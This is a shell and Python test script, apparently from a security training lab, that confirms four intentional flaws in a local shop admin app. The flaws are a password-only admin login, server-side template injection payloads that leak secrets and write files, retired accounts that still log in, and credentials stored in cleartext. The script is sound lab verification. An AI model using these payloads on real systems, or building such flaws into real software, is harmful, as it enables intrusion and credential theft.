#!/usr/bin/env bash
# main（脆弱性のある構成）で、4つの層の不具合が再現することを1件ずつ確かめる。
# 1件でも期待と違えば終了コード 1 で止まる。必要なもの：bash、python3、docker compose v2。
set -euo pipefail

cd "$(dirname "$0")/.."
export LAB_PORT="${LAB_PORT:-22220}"

python3 - <<'PY'
import json
import os
import re
import secrets
import subprocess
import sys
import time
import urllib.error
import urllib.request

BASE = f"http://127.0.0.1:{os.environ['LAB_PORT']}"
SERVICE = "jusnity-tpl-exec-lab"
OWNER_A = ("demo-shop-a.example", "password123")
OWNER_B = ("owner-b", "Lab-Owner-B-Pass-2026")
RETIRED = ("retired-staff-01", "Retired-Staff-Pass-2026")


def die(msg):
    print(f"FAIL: {msg}", file=sys.stderr)
    sys.exit(1)


def http(path, method="GET", token=None, data=None):
    body = json.dumps(data).encode("utf-8") if data is not None else None
    req = urllib.request.Request(BASE + path, data=body, method=method)
    if token:
        req.add_header("Authorization", f"Bearer {token}")
    if body is not None:
        req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            status, text = r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        status, text = e.code, e.read().decode("utf-8", "replace")
    try:
        return status, json.loads(text)
    except ValueError:
        return status, {"_raw": text}


def compose(*args):
    return subprocess.run(["docker", "compose", *args], capture_output=True, text=True, timeout=60)


def psql(sql):
    p = compose("exec", "-T", "db", "psql", "-U", "postgres", "-d", "lab_shop", "-v", "ON_ERROR_STOP=1", "-qAtc", sql)
    if p.returncode != 0:
        die(f"psql failed: {p.stderr.strip()[-300:]}")
    return p.stdout.strip()


print(f"=== [0] Waiting for {SERVICE} (vulnerable-main) on {BASE}/ready ===")
ready = False
for _ in range(60):
    try:
        st, d = http("/ready")
        if st == 200 and d.get("service") == SERVICE:
            if d.get("variant") != "vulnerable-main":
                die(f"expected variant 'vulnerable-main', got {d.get('variant')!r} (is solution still running?)")
            if d.get("accounts") == 3:
                ready = True
                break
    except Exception:
        pass
    time.sleep(1)
if not ready:
    die(f"{SERVICE} (vulnerable-main) did not become ready on {BASE} within 60s (another service on this port?)")


def password_login(cred):
    st, d = http("/admin/login", "POST", data={"member_id": cred[0], "password": cred[1]})
    if st != 200 or not isinstance(d.get("session"), str):
        die(f"expected password-only login of {cred[0]} to return a session, got {st} {d}")
    st2, d2 = http("/admin/integrations", token=d["session"])
    if st2 != 200:
        die(f"expected session of {cred[0]} to open /admin/integrations, got {st2} {d2}")
    return d["session"]


print("=== [1] Layer mfa: password alone gives an admin session (no second factor) ===")
token_a = password_login(OWNER_A)
st, d = http("/admin/login", "POST", data={"member_id": OWNER_A[0], "password": "wrong-password"})
if st != 401:
    die(f"expected wrong password to be rejected with 401 (control), got {st} {d}")
print("REPRODUCED mfa: guessable member ID + weak password produced a working admin session without a second factor.")

print("=== [2] Layer template_exec: template blocks run server-side functions ===")
payloads = [
    '<?lab env("LAB_SERVER_PROOF") ?>',
    "<?LAB   env('LAB_SERVER_PROOF');?>",
    '<?lab\nenv(\n"LAB_SERVER_PROOF"\n)\n?>',
]
for body in payloads:
    st, d = http("/admin/templates/preview", "POST", token_a, {"body": body})
    if st != 200 or d.get("rendered") != "lab-server-side-proof-demo":
        die(f"expected template {body!r} to leak the server-side proof, got {st} {d}")
st, d = http("/admin/templates/preview", "POST", token_a, {"body": '<?lab env("DATABASE_URL") ?>'})
if st != 200 or "lab_app_demo_pass" not in str(d.get("rendered")):
    die(f"expected template to leak the DB connection string, got {st} {d}")
mark = "plant-" + secrets.token_hex(6)
path = f"/tmp/lab_{mark}.txt"
st, d = http("/admin/templates/preview", "POST", token_a, {"body": f'<?lab write_file("{path}", "{mark}") ?>'})
if st != 200:
    die(f"expected write_file template to be accepted, got {st} {d}")
p = compose("exec", "-T", "app", "cat", path)
if p.returncode != 0 or p.stdout.strip() != mark:
    die(f"expected template to plant {path} in the app container, got rc={p.returncode} out={p.stdout!r} err={p.stderr.strip()[-200:]!r}")
st, d = http("/admin/templates/preview", "POST", token_a, {"body": "店舗：{{shop_name}}"})
if st != 200 or d.get("rendered") != "店舗：サンプル雑貨店A":
    die(f"expected normal placeholder rendering (control), got {st} {d}")
print("REPRODUCED template_exec: env() leaked server values (3 syntax variants) and write_file() planted a file on the server.")

print("=== [3] Layer inventory: an inactive (retired) account still logs in; deactivation keeps old sessions ===")
active = psql("SELECT active FROM lab_accounts WHERE member_id = 'retired-staff-01'")
if active != "f":
    die(f"expected retired-staff-01 to be inactive in the seed data, got {active!r}")
password_login(RETIRED)
token_b = password_login(OWNER_B)
if psql("UPDATE lab_accounts SET active = false WHERE member_id = 'owner-b' RETURNING member_id") != "owner-b":
    die("could not deactivate owner-b for the session check")
try:
    st, d = http("/admin/integrations", token=token_b)
finally:
    psql("UPDATE lab_accounts SET active = true WHERE member_id = 'owner-b'")
if st != 200:
    die(f"expected the old session of a deactivated account to keep working on main, got {st} {d}")
print("REPRODUCED inventory: retired-staff-01 (active=false) logged in, and owner-b's session survived deactivation.")

print("=== [4] Layer cred_enc: registered external credentials are stored in cleartext ===")
mark = "labsecret-" + secrets.token_hex(8)
st, d = http("/admin/integrations", "POST", token_a, {"service": "lab_check_store", "secret": mark})
if st != 200:
    die(f"expected credential registration to succeed, got {st} {d}")
st, d = http("/admin/integrations", token=token_a)
tails = {i.get("service"): i.get("secret_tail") for i in d.get("items", [])}
if st != 200 or tails.get("lab_check_store") != mark[-4:] or tails.get("lab_mall_api") != "7c41":
    die(f"expected the app to read back the stored credentials (control), got {st} {d}")
dump = compose("exec", "-T", "db", "pg_dump", "-U", "postgres", "--data-only", "lab_shop")
if dump.returncode != 0:
    die(f"pg_dump failed: {dump.stderr.strip()[-300:]}")
for plain in (mark, "demo-mall-key-a01-7c41", "demo-smtp-pass-a01-93d2"):
    if plain not in dump.stdout:
        die(f"expected cleartext {plain!r} in the database dump on main")
print("REPRODUCED cred_enc: a database dump alone shows the registered credentials in cleartext.")

print("ALL VULNERABILITY REPRODUCTION CHECKS PASSED")
PY
